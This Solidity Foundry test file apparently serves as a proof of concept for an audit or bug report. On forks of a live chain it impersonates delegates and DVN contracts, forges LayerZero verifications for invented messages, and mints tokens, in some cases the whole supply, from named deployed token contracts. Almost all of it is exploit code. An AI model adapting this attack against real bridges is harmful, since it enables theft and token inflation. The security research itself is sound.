// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal view returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; bool[] memory used = new bool[](u.o.length);
        for (uint256 i; i < u.ot; i++) { uint256 best = type(uint256).max; uint256 at; for (uint256 j; j < u.o.length; j++) { if (used[j]) continue; uint256 q = type(uint256).max - 1; try Dv(u.o[j]).quorum() returns (uint64 x) { q = x; } catch {} if (q < best) { best = q; at = j; } } used[at] = true; r[u.r.length + i] = u.o[at]; } }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

// The one account that may set the verifiers names itself as the only one, approves a message it invented, and gets tokens. By parithosh:01a257b2-46d3
// Each card at its own block. Run: RPC=<archive node> forge test -vv --match-contract 7507
contract Switch7507 is Lz {
    struct P { uint32 e; uint32 t; bytes c; }
    function setUp() public override {}
    function go(address app, uint32 eid, uint256 blk, address tok) internal { vm.createSelectFork(vm.envString("RPC"), blk); address who = EP2.delegates(app); emit log_named_address("may set the verifiers", who); emit log_named_uint("its code, bytes", who.code.length);
        (address lib,) = EP2.getReceiveLibrary(app, eid); T v = T(tok == address(0) ? Oa(app).token() : tok); uint256 s = v.totalSupply(); address[] memory r = new address[](1); r[0] = who; P[] memory p = new P[](1); p[0] = P(eid, 2, abi.encode(Ul(1, 1, 255, 0, r, new address[](0))));
        bytes memory cd = abi.encodeWithSignature("setConfig(address,address,(uint32,uint32,bytes)[])", app, lib, p); (bool ok,) = address(EP2).call(cd); require(!ok, "a stranger switched them"); emit log("a stranger may not switch the verifiers"); vm.prank(who); (ok,) = address(EP2).call(cd); require(ok, "switch");
        bytes32 peer = Oa(app).peers(eid); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; bytes32 g = keccak256("pq one key"); bytes memory m = tok == address(0) ? abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(1e6)) : abi.encode(uint256(1e6) << 160 | uint160(ME)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        vm.prank(who); Lb(lib).verify(hd, ph, 1); Lb(lib).commitVerification(hd, ph); EP2.lzReceive(Or(eid, peer, n), app, g, m, ""); uint256 b = v.balanceOf(ME); emit log_named_uint("it got, raw", b); emit log_named_uint("supply grew, raw", v.totalSupply() - s); require(b > 0, "not minted"); }
    function test_switch_df8ef8fe() public { go(0xDF8ef8FeF6fA5489d097652DEDfB6617Ce28A0d6, 30184, 26740000, address(0)); }
    function test_switch_ce7c3b5e() public { go(0xcE7C3B5E058C196a0EAAa21F8E4BF8C2C07C2935, 30102, 26740000, address(0)); }
    function test_switch_e868084c() public { go(0xE868084cf08F3c3db11f4B73a95473762d9463f7, 30102, 26740000, address(0)); }
    function test_switch_2d3a1adc() public { go(0x2D3A1adC8C81d79251876ed686C996554Fb31C1F, 30184, 26740000, address(0)); }
    function test_switch_b5130f47() public { go(0xb5130F4767AB0ACC579f25a76e8f9E977CB3F948, 30110, 26740000, address(0)); }
    function test_switch_840b20fa() public { go(0x840B20fA3D48Ac709fD841fcd878c3E8aaBd7087, 30109, 26740000, address(0)); }
    function test_switch_255f1b39() public { go(0x255f1B39172f65dC6406b8bEE8b08155C45Fe1b6, 30102, 26740000, address(0)); }
    function test_switch_4afc4522() public { go(0x4afc4522E896aeaCc83eA5322708aB64A9DE5d1D, 30181, 26740000, address(0)); }
    function test_switch_f97467c4() public { go(0xf97467C4a51266783c89d193fe69e78d231D0227, 30102, 26740000, address(0)); }
    function test_switch_2667f83d() public { go(0x2667F83DcB580894e26c7e67170Ac8EF044DcB66, 30110, 26740000, address(0)); }
    function test_switch_c56b154d() public { go(0xc56B154d3Be72101D7c82122AD41Ce00DA264467, 30110, 26740000, address(0)); }
    function test_switch_0fc036cf() public { go(0x0fC036CFD300519170F90b21b92A4349D2DAbbAE, 30102, 26740000, address(0)); }
    function test_switch_f9707060() public { go(0xF970706063b7853877F39515C96932D49d5AC9Cd, 30102, 26740000, address(0)); }
}

// Each route that needs fewer keys than the one in the card's first run: the whole supply minted again on the verifiers' own quorums of test keys
contract Cheaper7507 is Lz {
    function go(address app, uint32 eid) internal { T v = T(Oa(app).token()); uint256 s = v.totalSupply(); uint64 sd = uint64(s / 10 ** (uint256(v.decimals()) - Oa(app).sharedDecimals())); emit log_named_uint("supply before, whole", s / 10 ** v.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), sd); deliver(app, eid, m, true, v); uint256 g = deliver(app, eid, m, false, v); emit log_named_uint("supply grew, raw", v.totalSupply() - s); require(g > 0, "nothing minted"); }
    function test_840b20fa_polygon() public { go(0x840B20fA3D48Ac709fD841fcd878c3E8aaBd7087, 30109); }
    function test_4afc4522_mantle() public { go(0x4afc4522E896aeaCc83eA5322708aB64A9DE5d1D, 30181); }
}
